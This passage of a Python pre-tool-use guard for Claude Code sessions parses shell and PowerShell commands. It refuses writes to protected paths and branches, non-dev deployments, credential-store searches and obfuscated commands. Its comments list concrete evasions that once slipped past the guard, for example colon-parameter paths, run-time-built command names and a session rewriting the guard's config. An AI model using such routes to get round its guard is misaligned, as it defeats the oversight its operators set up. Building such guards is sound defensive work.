    if name == "find" and not powershell:
        return bool(FIND_PRINT_CHANGERS & set(args))
    if name in ("select-object", "select") and powershell:
        skip = False
        for arg in lowered:
            if skip:
                skip = False
            elif not arg.startswith("-") or len(arg) < 2 or any(option.startswith(arg) for option in SELECT_CHANGING) \
                    or not any(option.startswith(arg) for option in SELECT_KEEPING):
                return True
            else:
                skip = any(option.startswith(arg) for option in SELECT_KEEPING_WITH_VALUE)
        return False
    if name == "grep":
        skip = False
        for arg in args:
            if skip:
                skip = False
            elif arg.startswith("--"):
                if arg.split("=", 1)[0] not in GREP_KEEPING_LONG:
                    return True
                skip = arg in ("--regexp", "--file")
            elif arg.startswith("-") and len(arg) > 1:
                letters = arg[1:]
                for position, letter in enumerate(letters):
                    if letter in "ef":
                        skip = position == len(letters) - 1  # `-e PATTERN`; `-ePATTERN` holds its value
                        break
                    if letter not in GREP_KEEPING_LETTERS:
                        return True
        return False
    if name in ("head", "tail"):
        return any(arg.startswith(("-c", "--bytes")) for arg in args)
    if name == "uniq":
        return any(arg == "--count" or (re.fullmatch(r"-[A-Za-z]+", arg) and "c" in arg) for arg in args)
    return False


# Of those, the ones that copy or move what they are handed into a destination.
PIPE_COPIERS = frozenset({"copy-item", "cpi", "cp", "copy"})
PIPE_MOVERS = frozenset({"mv", "move-item", "mi", "move"})
PIPE_FED_UNKNOWN = ("This writes the paths it is handed through a pipe or by xargs, and the guard cannot read them "
                    "from what feeds it. Name the paths on the command itself.")
NUL_FINDING_REASON = "The command holds a NUL character, which no path or word the guard reads can hold."


# PowerShell switches a listing or writer takes, and the colon values that turn one on or off.
POWERSHELL_SWITCHES = ("-recurse", "-force", "-file", "-directory", "-hidden", "-system", "-readonly", "-name",
                       "-followsymlink", "-whatif", "-confirm")
SWITCH_VALUES = {"true": True, "1": True, "false": False, "0": False}


def is_switch(parameter: str) -> bool:
    """Whether `-X` abbreviates one of POWERSHELL_SWITCHES, as PowerShell accepts any unambiguous prefix."""
    lowered = parameter.lower()
    return len(lowered) >= 2 and any(switch.startswith(lowered) for switch in POWERSHELL_SWITCHES)


def colon_parameters(argv: list[str], raw: list[str]) -> tuple[list[str], list[str]]:
    """PowerShell's `-Path:value` as `-Path value` (`Set-Content -Path:requirements/… -Value x` wrote past the
    path rules). A switch's `-Recurse:$true` is the switch alone."""
    words, raws = argv[:1], raw[:1]
    for word, raw_word in zip(argv[1:], raw[1:]):
        match = re.fullmatch(r"(-[A-Za-z]+):(.+)", word, re.DOTALL)
        if match:
            switch, value = match.group(1), match.group(2).strip().lower()
            if is_switch(switch) and value.lstrip("$") in SWITCH_VALUES:
                # `-Recurse:1` is the switch on, as `-Recurse:$true` is; `:0` and `:$false` are it off.
                if SWITCH_VALUES[value.lstrip("$")]:
                    words.append(switch)
                    raws.append(switch)
                continue
            raw_value = raw_word[len(switch) + 1:]
            words.append(switch)
            raws.append(switch)
            if value not in ("$true", "$false"):
                words.append(match.group(2))
                raws.append(raw_value)
            continue
        words.append(word)
        raws.append(raw_word)
    return words, raws


def is_folder_target(landing: str, resolved: list[str], cwd: str, repo: Repo, sources: int,
                     named_by_option: bool) -> bool:
    """Whether a copy or move's destination is a folder the sources land in under their own names: written with a
    trailing slash, named by `-t`/`--target-directory`, the destination of several sources, or a folder now.
    `resolved`: the paths the destination names once expanded (resolve_target) — `"$CLAUDE_PROJECT_DIR/docs"`
    was asked about unexpanded, read as no folder, and `cp x/database-erd.md "$CLAUDE_PROJECT_DIR/docs"` passed."""
    if named_by_option or sources > 1 or landing.endswith(("/", "\\")):
        return True
    for path in resolved:
        rel = relative_to_root(path, cwd, repo.root)
        if (repo.is_folder(rel) if rel else os.path.isdir(to_native(expand_home(path)))):
            return True
    return False


# The call (`&`) or dot (`.`) operator given a built name: a parenthesised expression or a variable (Book D140).
POWERSHELL_BUILT_COMMAND = re.compile(r"(?:^|[;|{(\n]|&&|\|\|)\s*[&.]\s*[($]")
# `git @name`: arguments splatted from a variable.
POWERSHELL_SPLATTED_GIT = re.compile(r"(?:^|[\s;|{(&])git(?:\.exe)?\s+(?:\S+\s+)*@\w", re.IGNORECASE)


def shell_findings(command: str, cwd: str, repo: Repo, powershell: bool, depth: int = 0) -> list[Finding]:
    if len(command) > MAX_COMMAND:
        return [unparsed(f"The command is over {MAX_COMMAND // 1024} KB, longer than the guard reads within its "
                         "time limit.")]
    # PowerShell runs a command whose name is built when it runs (`& ("gi"+"t") push`, `& (gcm gi*)`, `& $g`), and
    # `git @args` splats arguments the guard cannot see (Book D140).
    if powershell and (POWERSHELL_BUILT_COMMAND.search(command) or POWERSHELL_SPLATTED_GIT.search(command)):
        return [hidden("PowerShell builds this command's name or arguments when it runs, so the guard cannot read "
                       "what runs. Write the command and its arguments out.")]
    if depth > MAX_NESTING:
        return [unparsed("This nests commands deeper than the guard follows.")]
    if depth == 0 and (any(mark in command for mark in GUARD_MARKS) or "__guard_substitution_" in command):
        return [hidden("The command holds the characters the guard uses to mark what it has read.")]
    if "\0" in command:
        return [hidden(NUL_FINDING_REASON)]
    if powershell:
        command = command.translate(POWERSHELL_LOOKALIKES)
    try:
        kept, expanded = split_heredocs(command, powershell)
        outer, inner = lift_substitutions(kept, powershell)
        bodies = lift_substitutions(expanded, powershell, quoting=False)[1]
        tokens = tokenize(normalize(outer, powershell))
    except Unclosed as error:
        return [unparsed(f"The command has {error}.")]
    except Unparsed as error:
        return [hidden(f"The command has {error}.")]
    if any("\0" in token for token in tokens):
        return [hidden(NUL_FINDING_REASON)]  # `$'\x00'`
    findings = [finding for body in bodies for finding in shell_findings(body, cwd, repo, powershell, depth + 1)]
    if powershell:
        findings += environment_read_findings(outer)
        set_by_dotnet = environment_setter_assignments(outer)
        if set_by_dotnet is None:
            findings.append(hidden("`SetEnvironmentVariable` sets a variable or a value built when it runs. Write "
                                   "`$env:NAME = 'value'`."))
        else:
            findings += environment_findings([], set_by_dotnet)
    subshells: list[str] = []
    pushed: list[str] = []  # pushd's stack
    called = False
    commands = simple_commands(tokens)
    # The variables this command line sets, read strictly (LineVariables); and those it fills from a secret.
    variables = LineVariables(commands, inner, command, powershell, cwd, repo.root)
    secret_names = secret_copies([[unmark(word) for word in each.words] for each in commands], powershell)
    order = -1
    piped = False
    listed: tuple[list[str], str] | None = None  # what the command before a pipe lists, and from where
    listed_store = False  # whether that is a walk of a folder holding a credential store
    feeds: tuple[list[str], str] | None = None
    feeds_store = False

    switched_to = ""  # a protected branch an earlier part of this command switched to
    for raw_segment in segments(tokens):
        check_deadline()
        if raw_segment == PIPE:
            piped, feeds, feeds_store = True, listed, listed_store
            continue
        if raw_segment == SUBSHELL_OPEN:
            subshells.append(cwd)
            continue
        if raw_segment == SUBSHELL_CLOSE:
            cwd = subshells.pop() if subshells else cwd
            continue
        if raw_segment == CALL:
            called = True
            continue
        order += 1
        call, called = called, False
        fed, fed_paths, fed_store = piped, feeds, feeds_store
        piped, feeds, feeds_store, listed, listed_store = False, None, False, None, False
        segment = [unmark(token) for token in raw_segment]
        # A substitution runs where it stands, before the command around it: judged first, from here.
        for token in segment:
            for number in SUBSTITUTION_WORD.findall(token):
                if int(number) < len(inner):
                    findings += shell_findings(inner[int(number)], cwd, repo, powershell, depth + 1)
        findings += environment_findings(segment)
        if powershell and any(SCRIPT_BLOCK_BUILDERS.search(token) for token in segment):
            findings.append(hidden("A script block built from text runs that text."))
        if program(segment[0]) in ("set-alias", "sal", "new-alias", "nal") or (
                program(segment[0]) == "alias" and any("=" in arg for arg in segment[1:])):
            findings.append(hidden("An alias hides the command it runs from the guard. Run the command itself."))
        unwrapped = unwrap(segment, raw_segment, cwd, repo, powershell)
        findings += unwrapped.findings or []
        argv, raw, here = unwrapped.argv, unwrapped.raw, unwrapped.cwd
        if powershell and argv:
            argv, raw = colon_parameters(argv, raw)
        # Before the empty check: `env` alone strips to nothing, and it prints every variable.
        findings += private_shell_findings(argv or segment, segment, here, powershell, secret_names)
        runner = unwrapped.runner
        if runner:
            # `op run --no-masking -- …` prints what it hands over; `uv run graphify` runs a banned tool.
            findings += private_shell_findings(runner, segment, here, powershell, secret_names)
            findings += banned_tool_findings(program(runner[0]), runner[1:])
        if unwrapped.prints_environment and segment != ["env"]:
            findings.append(private_finding("This command prints"))
        if not argv:
            continue
        # bash runs a word built at run time as a command; PowerShell does after `&` or `.`.
        if (not powershell or call or segment[0] == ".") and (
                (EXPANSION.search(raw[0]) and EXPANSION.search(expand_known(argv[0]))) or SUBSTITUTION_WORD.search(raw[0])):
            findings.append(hidden("The command's name is built when it runs."))
        name = program(argv[0])
        args, raw_args = argv[1:], raw[1:]
        findings += archive_shell_findings(name, args, here, repo)

        # What this command lists, for a writer or a reader after a pipe.
        roots = listing_roots(name, args, powershell)
        if roots is not None:
            listed = None if bare_names_elsewhere(name, args, powershell, roots, here) or \
                changes_paths(name, args, powershell) else (roots, here)
            listed_store = recursive_listing(name, args, powershell) and any(
                search_reaches_store(root, here) for root in roots)
        elif fed and name in PIPE_FILTERS:
            # A filter that hands on something else hands on what the guard cannot read.
            listed, listed_store = None if changes_paths(name, args, powershell) else fed_paths, fed_store
        if fed and fed_store and (name in PIPE_READERS or unwrapped.through_xargs):
            findings.append(private_finding(STORE_SEARCH))

        if encoded_command(argv):
            findings.append(hidden("An encoded PowerShell command cannot be read before it runs."))
        findings += nested_findings(argv, raw, here, repo, depth, unwrapped.xargs_replaces) or []
        if name in EVALUATORS or name in POWERSHELL_EVALUATORS:
            findings += evaluated_findings(name, args, raw_args, here, repo, depth, unwrapped.xargs_replaces)
        if name == "parallel" and not powershell:
            findings += parallel_findings(args, raw_args, here, repo, depth)
        if name in ("make", "gmake") and make_reads_input(args):
            findings.append(unparsed("make reads its makefile, and so every command it runs, from its input."))
        if powershell and name in START_PROCESS and not (name == "start" and args[:1] and args[0].startswith("/")):
            findings += start_process_findings(argv, raw, here, repo, depth)
        elif name in LAUNCHERS:
            launched = unwrap(segment, raw_segment, cwd, repo, False)
            if launched.argv and launched.argv != argv:
                findings += shell_findings(" ".join(quoted(word) for word in launched.argv), here, repo, powershell,
                                           depth + 1)
        if name == "find" and not powershell:
            findings += find_findings(args, raw_args, here, repo, depth)
            # `find ~ -exec grep token {} +` reads every file it finds.
            if FIND_EXEC & set(args) and listed_store:
                findings.append(private_finding(STORE_SEARCH))

        if name in ("cd", "chdir", "set-location", "sl", "pushd", "push-location", "popd", "pop-location"):
            if name in ("popd", "pop-location"):
                cwd = pushed.pop() if pushed else UnknownCwd(repo.root)
                continue
            where = flag_value(args, "-Path", "-path", "-LiteralPath", "-literalpath") or next(
                (arg for arg in args if not arg.startswith("-") or arg == "-"), None)
            if name in ("pushd", "push-location"):
                pushed.append(cwd)
            if where is None:
                cwd = change_dir(cwd, "~" if name in ("cd", "chdir") and not powershell else "-", repo)
            elif known_substitution(where, inner, SHOW_TOPLEVEL):
                cwd = repo.root if repo.knows(cwd) and (relative_to_root(cwd, repo.root, repo.root) or
                                                         os.path.normcase(os.path.realpath(cwd)) ==
                                                         os.path.normcase(os.path.realpath(repo.root))) \
                    else UnknownCwd(repo.root)
            else:
                cwd = change_dir(cwd, where, repo)
            continue

        if name == "git":
            # `$(git branch --show-current)` is HEAD: the guard knows that answer.
            git_args = ["HEAD" if known_substitution(arg, inner, CURRENT_BRANCH) else arg for arg in args]
            sub_at = git_subcommand(git_args)
            sub = git_args[sub_at].lower() if sub_at < len(git_args) else ""

            def built(position: int) -> bool:
                word = raw_args[position] if position < len(raw_args) else ""
                return bool(word) and bool((EXPANSION.search(word) and EXPANSION.search(expand_known(git_args[position])))
                                           or SUBSTITUTION_WORD.search(word))

            # `x=push; git "$x" origin main`: a git command built when it runs is not judged as `push` (Book D147).
            if sub_at < len(git_args) and built(sub_at):
                findings.append(hidden("The git command's name is built when it runs."))
            # The branch is read before the command runs: `git checkout main && git push` committed or pushed on
            # main unseen (Book D129). What follows a switch to a protected branch is judged as on it.
            fast_forward_only = sub == "pull" and "--ff-only" in git_args[sub_at + 1:]
            if switched_to and sub in BRANCH_WRITERS and not fast_forward_only:
                findings.append(Finding(
                    "commit-protected-branch", DENY,
                    f"This command switches to {switched_to}, which is reached by pull request only, and then runs "
                    f"`git {sub}` there. Work on a branch of your own: `git checkout -b <branch>`.", None))
            if sub in ("checkout", "switch"):
                at = next((i for i in range(sub_at + 1, len(git_args)) if not git_args[i].startswith("-")), None)
                target = git_args[at] if at is not None else ""
                creates = any(arg in ("-b", "-B", "-c", "-C", "--orphan") for arg in git_args[sub_at + 1:])
                paths_only = "--" in git_args[sub_at + 1:]  # `git checkout main -- file` stays on this branch
                # `git checkout -` and `@{-1}` go back to a branch the command line does not name (Book D152).
                previous = "-" in git_args[sub_at + 1:] or bool(re.fullmatch(r"@\{-\d+\}", target))
                if not creates and not paths_only and target in rules().protected_branches:
                    switched_to = target
                elif not creates and not paths_only and (previous or (at is not None and built(at))):
                    # `git checkout $(echo main) && git commit`: a branch the guard cannot name may be protected.
                    switched_to = "a branch named when it runs"
            # `git symbolic-ref HEAD refs/heads/main` switches to main; `git rebase <upstream> main` checks main out.
            words = [i for i in range(sub_at + 1, len(git_args)) if not git_args[i].startswith("-")
                     and not (sub == "symbolic-ref" and git_args[i - 1] == "-m")]
            switched_at = words[1] if sub == "symbolic-ref" and len(words) == 2 and git_args[words[0]] == "HEAD" \
                else None
            if sub == "rebase" and rebased_branch(git_args[sub_at + 1:]) is not None:
                switched_at = sub_at + 1 + rebased_branch(git_args[sub_at + 1:])
            if switched_at is not None:
                if re.sub(r"^refs/heads/", "", git_args[switched_at]) in rules().protected_branches:
                    switched_to = re.sub(r"^refs/heads/", "", git_args[switched_at])
                elif built(switched_at):
                    switched_to = "a branch named when it runs"
                    if sub == "rebase":
                        findings.append(hidden("This rebase rewrites a branch named when it runs."))
            findings += git_findings(git_args, here, repo)
            if unwrapped.through_xargs and args[git_subcommand(args):][:1] == ["push"]:
                findings.append(hidden("xargs adds this push's destination from its input."))
        elif name == "dotnet" and args[:1] == ["ef"] and rules().dotnet_ef:
            findings += dotnet_ef_findings(args[1:])
        elif name == "dotnet-ef" and rules().dotnet_ef:
            findings += dotnet_ef_findings(args)
        elif name == "pdftotext" and not pdftotext_prints(argv):
            # pdftotext writes its last argument, or `<input>.txt` beside the PDF without one. The FSD
            # is read with it (/book:fact-check, /book:self-review), so it may only print: `pdftotext … <file> -`.
            # A redirect is the shell's, not an argument: `pdftotext f.pdf - 2>&1` prints.
            findings.append(Finding(
                "pdftotext-output-file", DENY,
                "pdftotext writes a file unless its last argument is `-`. Print to the terminal instead.", None))
        elif name == "rclone":
            findings += rclone_findings(args)
        findings += banned_tool_findings(name, args)
        findings += unnamed_write_findings(name, args, raw[0] if raw else "")

        if name in ("ssh", "scp", "rsync", "az", "kubectl", "helm") or (
            name in ("docker", "docker-compose", "podman") and ("compose" in args or name == "docker-compose")
        ):
            if rules().non_dev_target.search(" ".join(args)):
                findings.append(Finding(
                    "deploy-non-dev", DENY,
                    "This names UAT or production. Deployment from here is DEV and QA only; the rest goes "
                    "through the team's release process.", None))
        elif any(factory_deploy_target(program(words[0]), words[1:]) not in (None, "DEV", "QA")
                 for words in (argv, runner) if words):
            # `book deploy` runs its ssh and compose inside its own process, where the check above never
            # sees them: the environment it is given is the one word to judge. deploy.py refuses as well.
            findings.append(Finding(
                "deploy-non-dev", DENY,
                "book deploy targets DEV and QA only. UAT and production go through the team's release "
                "process.", None))

        positional = [arg for arg in args if not arg.startswith("-")]
        raw_positional = [raw_arg for arg, raw_arg in zip(args, raw_args) if not arg.startswith("-")]
        destination_options = ("-t", "--target-directory", "-Destination", "-destination", "-NewName", "-newname")
        by_option = flag_value(args, *destination_options) or (
            target_directory(args) if name in ("mv", "cp", "install", "ln") else None)
        raw_by_option = flag_value(raw_args, *destination_options) or (
            target_directory(raw_args) if name in ("mv", "cp", "install", "ln") else None)
        destination = by_option or (positional[-1] if name in MOVERS and len(positional) > 1 else None)
        # Read from the raw words, so a quoted `>` redirects nothing and a single-quoted `$` expands nothing.
        targets = write_targets(name, raw_args)
        # A link made inside the project sends later writes through it to wherever it points (Book D140).
        link = link_path(name, args)
        if link is not None and relative_to_root(link, here, repo.root) is not None:
            findings.append(Finding("unnamed-write", ASK, "This makes a link inside the project; a write through "
                                    "it lands where it points, which the guard cannot follow. A person "
                                    "confirms it.", None))
        for raw_target in redirect_targets(raw) + targets:
            target = unmark(raw_target)
            whole = name in WHOLE_FOLDER_WRITERS and target in args and not (name in MOVERS and target == destination)
            findings += write_path_findings(target, here, repo, whole, raw_target, variables, powershell, order, inner)

        # A writer handed its paths by a pipe or by xargs is judged on what the listing before it names.
        writes = name in WRITES_ALL_ARGS or name in WRITES_DESTINATION or name in CONTENT_WRITERS or (
            name in IN_PLACE_EDITORS and any(IN_PLACE_FLAG.match(arg) for arg in args))
        sources_from_pipe: list[str] = []
        if (powershell and fed and name in PIPE_FED_CMDLETS and not cmdlet_paths(args)) or (
                unwrapped.through_xargs and writes):
            replace = unwrapped.xargs_replace if unwrapped.through_xargs else None
            if replace and any(replace in arg and arg != replace for arg in args):
                # `xargs -I{} rm -rf {}/../Migrations`: the paths reach the writer changed.
                findings.append(hidden(XARGS_INSIDE_WORD))
            elif fed and fed_paths is not None:
                paths, where = fed_paths
                copies = name in WRITES_DESTINATION or name in PIPE_COPIERS
                # A copy or a move lands each path in its destination (a mover's destination went unjudged).
                if copies or name in PIPE_MOVERS:
                    sources_from_pipe = paths
                for path in [] if copies else paths:
                    if name in IN_PLACE_EDITORS:
                        # An in-place editor changes the files listed, not whole folders: a folder listed
                        # hands it what lies beneath.
                        findings += write_path_findings(path, where, repo, False, powershell=powershell)
                        if not any(char in path for char in "*?["):
                            findings += write_path_findings(path.rstrip("/") + "/**/*", where, repo, False,
                                                            powershell=powershell)
                    else:
                        findings += write_path_findings(path, where, repo, True, powershell=powershell)
            else:
                findings.append(hidden(PIPE_FED_UNKNOWN))

        # A copy, move or link into a folder lands each source there under its own name.
        landing = destination if name in MOVERS else (write_targets(name, args) or [None])[0] \
            if name in WRITES_DESTINATION else None
        raw_landing = raw_by_option or (raw_positional[-1] if landing and raw_positional else None) or landing
        sources = [(arg, raw_arg) for arg, raw_arg in zip(positional, raw_positional) if landing and arg != landing]
        # A listed folder hands over what it holds, under any name; a glob, names it matches (`x/**/*.md`: `*.md`).
        for path in sources_from_pipe:
            last = path.replace("\\", "/").rstrip("/").rsplit("/", 1)[-1]
            sources.append((last, last) if any(char in last for char in "*?[") else ("*", "*"))
        if landing and sources:
            landed = resolve_target(raw_landing, here, repo.root, variables, powershell, order, inner)
            into_folder = is_folder_target(landing, [] if landed.refusal else landed.paths, here, repo, len(sources),
                                           bool(by_option))
            for source, raw_source in sources:
                name_there = source.replace("\\", "/").rstrip("/").rsplit("/", 1)[-1]
                findings += claude_settings_findings(landing.rstrip("/\\") + "/" + name_there, here, folder_too=True)
                if into_folder and name_there not in ("", ".", ".."):
                    raw_there = raw_landing.rstrip("/\\") + "/" + raw_source.replace("\\", "/").rstrip("/").rsplit("/", 1)[-1]
                    findings += write_path_findings(unmark(raw_there), here, repo, False, raw_there, variables, powershell,
                                                    order, inner)
    return findings


def cmdlet_paths(args: list[str]) -> list[str]:
    """The paths a PowerShell cmdlet names itself: `-Path`/`-LiteralPath` and its positional words, not the values
    of its other parameters (`-Destination`, `-Value`, `-Filter`…)."""
    paths, skip = [], False
    for index, arg in enumerate(args):
        lowered = arg.lower()
        if skip:
            skip = False
        elif lowered in POWERSHELL_PATH_OPTIONS:
            paths.extend(args[index + 1:index + 2])
            skip = True
        elif lowered.startswith("-") and len(lowered) > 2 and any(
                option.startswith(lowered) for option in (*POWERSHELL_VALUE_OPTIONS, "-destination", "-newname",
                                                          "-credential", "-erroraction", "-warningaction")):
            skip = True
        elif not arg.startswith("-"):
            paths.append(arg)
    return paths


# ---------------------------------------------------------------- decision

def evaluate(payload: dict, repo: Repo) -> list[Finding]:
    tool = payload.get("tool_name", "")
    tool_input = payload.get("tool_input") or {}
    cwd = payload.get("cwd") or repo.root
    if tool in READ_TOOLS:
        return read_tool_findings(tool, tool_input, cwd) or archive_tool_findings(tool, tool_input, cwd, repo)
    if tool in FILE_TOOLS:
        return private_file_tool_findings(tool_input, cwd) + file_tool_findings(tool, tool_input, cwd, repo)
    if tool.startswith("mcp__"):
        return mcp_private_findings(tool_input) + drive_connector_findings(tool)
    if tool in SHELL_TOOLS:
        try:
            return shell_findings(str(tool_input.get("command", "")), cwd, repo, powershell=tool == "PowerShell")
        except TooSlowToJudge:
            return [hidden("The command is too long, or names more paths, than the guard can judge within its time "
                           "limit: too much to judge in time. Split it, or name the files themselves.")]
    return []


def decide(findings: list[Finding], mode: str) -> dict | None:
    """The hook's stdout, or None to allow silently."""
    if not findings:
        return None
    refusals = [f for f in findings if f.level == DENY and mode == "enforce"]
    warnings = [f for f in findings if f.level == DENY and mode != "enforce"]
    questions = [f for f in findings if f.level == ASK]
    notes = [f for f in findings if f.level == NOTE]

    def lines(group: list[Finding]) -> str:
        return " ".join(f"[{f.rule}] {f.reason}" for f in group)

    if refusals:
        output = {"permissionDecision": "deny", "permissionDecisionReason": "guard: " + lines(refusals)}
    elif questions:
        output = {"permissionDecision": "ask", "permissionDecisionReason": "guard: " + lines(questions)}
    else:
        output = {}
    if warnings:
        output["additionalContext"] = (
            "guard (warn-only, not yet enforcing): this call breaks a CLAUDE.md rule and will be refused "
            "once the guard enforces. " + lines(warnings)
        )
    if notes:
        output["additionalContext"] = (output.get("additionalContext", "") + " guard (allowed, a note): "
                                       + lines(notes)).strip()
    return {"hookSpecificOutput": {"hookEventName": "PreToolUse", **output}}


def base_mode() -> str | None:
    """The mode guard-config.json holds on the base branch (`base_ref`); None when that cannot be read."""
    try:
        top = subprocess.run(["git", "rev-parse", "--show-toplevel"], cwd=HERE, capture_output=True, text=True,
                             timeout=10)
        if top.returncode != 0:
            return None
        rel = os.path.relpath(CONFIG_PATH, top.stdout.strip()).replace(os.sep, "/")
        shown = subprocess.run(["git", "show", f"{rules().base_ref}:{rel}"], cwd=top.stdout.strip(),
                               capture_output=True, text=True, timeout=10)
        if shown.returncode != 0:
            return None
        return str(json.loads(shown.stdout).get("mode", "enforce")).lower()
    except Exception:  # noqa: BLE001 — any failure reads as "not warn": the guard then enforces
        return None


def load_mode() -> str:
    """
    `FACTORY_GUARD_MODE`, set by the person outside the session, else guard-config.json — whose `warn` holds only
    when the base branch holds it too: the file is in the repository, so one write a session makes to it, by a
    tool the guard does not know writes, must not turn every refusal into a warning.
    """
    override = os.environ.get("FACTORY_GUARD_MODE", "").strip().lower()
    if override in ("warn", "enforce"):
        return override
    try:
        with open(CONFIG_PATH, encoding="utf-8") as handle:
            mode = str(json.load(handle).get("mode", "enforce")).lower()
    except (OSError, ValueError, AttributeError):  # unreadable, not JSON, or not an object
        return "enforce"
    if mode == "warn" and base_mode() != "warn":
        return "enforce"
    return mode if mode in ("warn", "enforce") else "enforce"


def log(root: str, payload: dict, findings: list[Finding], mode: str,
        now: Callable[[], datetime.datetime] = lambda: datetime.datetime.now(datetime.timezone.utc)) -> None:
    command = str((payload.get("tool_input") or {}).get("command", ""))
    entry = {
        "at": now().isoformat(timespec="seconds"),
        "mode": mode,
        "tool": payload.get("tool_name"),
        "session": payload.get("session_id"),
        # The reason is the guard's own sentence, never the command's text, so a later count can say which
        # of a rule's cases fire.
        "findings": [{"rule": f.rule, "level": f.level, "path": f.path, "reason": f.reason[:REASON_LOGGED]}
                     for f in findings],
        "commandSha256": hashlib.sha256(command.encode("utf-8")).hexdigest() if command else None,
    }
    try:
        path = os.path.join(root, LOG_RELATIVE)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "a", encoding="utf-8") as handle:
            handle.write(json.dumps(entry) + "\n")
    except OSError as error:
        # The decision stands either way; the person is told the record of it is missing.
        sys.stderr.write(f"guard: could not write {LOG_RELATIVE} ({type(error).__name__}); the decision stands.\n")


def repository_top(start: str) -> str | None:
    """The nearest folder up from `start` holding `.git` (a folder, or a worktree's or submodule's file), else None."""
    here = os.path.abspath(start)
    while True:
        if os.path.exists(os.path.join(here, ".git")):
            return os.path.normpath(here)
        parent = os.path.dirname(here)
        if parent == here:
            return None
        here = parent


def find_root(payload: dict) -> str:
    """
    The repository's top folder: the nearest folder up from the call's cwd that holds `.git` (a folder, or the file
    a worktree or submodule has). The guard runs on every call, and starting git for this cost more than the rest
    of a read's judgement on Windows; git answers only where its environment moves the repository (GIT_DIR). The
    path keeps the form of the cwd (no junction or subst drive resolved), as the tool paths the guard compares do.
    A cwd in no repository at all (the project's parent folder, say) is judged as the project Claude Code opened
    (CLAUDE_PROJECT_DIR): judged as its own folder, a write to `<repo>/requirements/` from above it went through
    (Book D126).
    """
    start = payload.get("cwd") or os.environ.get("CLAUDE_PROJECT_DIR") or os.getcwd()
    if not (os.environ.get("GIT_DIR") or os.environ.get("GIT_WORK_TREE")):
        top = repository_top(start)
        project = os.environ.get("CLAUDE_PROJECT_DIR")
        if top is None and project:
            top = repository_top(project)
        return top or os.path.normpath(start)
    try:
        done = subprocess.run(["git", "rev-parse", "--show-toplevel"], cwd=start,
                              capture_output=True, text=True, timeout=10)
        if done.returncode == 0 and done.stdout.strip():
            return os.path.normpath(done.stdout.strip())
    except (OSError, subprocess.SubprocessError):
        pass
    return os.path.normpath(start)


def main() -> int:
    """
    Never fails silently. Claude Code runs the tool call when a hook exits non-zero, so an
    unexpected error here would look exactly like a pass (the review's LOW-1): it is caught —
    the one broad catch in the guard, for that reason — and said in the session.
    """
    try:
        return guard()
    except Exception as error:  # noqa: BLE001 — see the docstring
        sys.stdout.write(json.dumps(did_not_run(LAST_TOOL[0], f"unexpected {type(error).__name__}", *LAST_CALL)))
        return 0


LAST_TOOL = [""]  # the tool of the call being judged, for did_not_run after a crash
LAST_CALL: list = [None, None]  # its payload and project root


def unjudged_read_is_safe(payload: dict | None, root: str | None) -> bool:
    """A read the guard may let through unjudged: inside the project, naming no credential store."""
    if not payload or not root:
        return False
    tool_input = payload.get("tool_input") or {}
    cwd = str(payload.get("cwd") or root)
    target = str(tool_input.get("file_path") or tool_input.get("notebook_path") or tool_input.get("path") or cwd)
    try:
        absolute = absolute_path(target, cwd)
        top = absolute_path(root, root)
        lowered = absolute.lower() + "/"
        markers = private_markers()
    except Exception:  # noqa: BLE001 — what cannot be read as a path is no safe read
        return False
    inside = absolute == top or absolute.startswith(top.rstrip("/") + "/")
    return inside and not any(marker.lower() in lowered for marker in markers)


def did_not_run(tool: str, why: str, payload: dict | None = None, root: str | None = None) -> dict:
    """
    The guard could not judge this call. It refuses anything that could write, run a command or reach
    a protected file — a guard that fails open turns every rule off for the session — and lets a plain
    read inside the project through with a note, so the session can still look at what broke. A read
    outside it, or of a credential store, is refused: unjudged, it could reach a person's private settings.
    A person repairs the guard; a session cannot route around it.
    """
    message = (f"guard: did not run — {why}. Reads inside the project still work; writes, commands and other "
               "reads are refused until a person repairs the guard (devtools/README.md, the guard). Report this.")
    if tool in READ_TOOLS and unjudged_read_is_safe(payload, root):
        return {"hookSpecificOutput": {"hookEventName": "PreToolUse", "additionalContext": message}}
    return {"hookSpecificOutput": {"hookEventName": "PreToolUse", "permissionDecision": "deny",
                                   "permissionDecisionReason": message}}


def guard() -> int:
    try:
        return judge_call()
    finally:
        # One call's deadline: a process that judges again (the tests) starts without it (Book D150).
        DEADLINE[0] = None


def judge_call() -> int:
    try:
        # As UTF-8, which is what Claude Code sends: Windows' default codepage turned `…` into three
        # other characters, and a pattern then read text that was never written.
        payload = json.loads(sys.stdin.buffer.read().decode("utf-8", errors="replace"))
    except ValueError:
        sys.stdout.write(json.dumps(did_not_run("", "the call it was sent was not JSON")))
        return 0
    DEADLINE[0] = time.monotonic() + DEADLINE_SECONDS
    LAST_TOOL[0] = str(payload.get("tool_name", ""))
    root = find_root(payload)
    LAST_CALL[:] = [payload, root]
    mode = load_mode()
    try:
        findings = evaluate(payload, Repo(root))
    except (RulesUnavailable, GitUnavailable) as error:
        # Refuse, rather than allow: a guard that did not run must not look like one that passed.
        sys.stdout.write(json.dumps(did_not_run(LAST_TOOL[0], str(error), payload, root)))
        return 0
    decision = decide(findings, mode)
    if decision is not None:
        log(root, payload, findings, mode)
        sys.stdout.write(json.dumps(decision))
    return 0


if __name__ == "__main__":
    sys.exit(main())
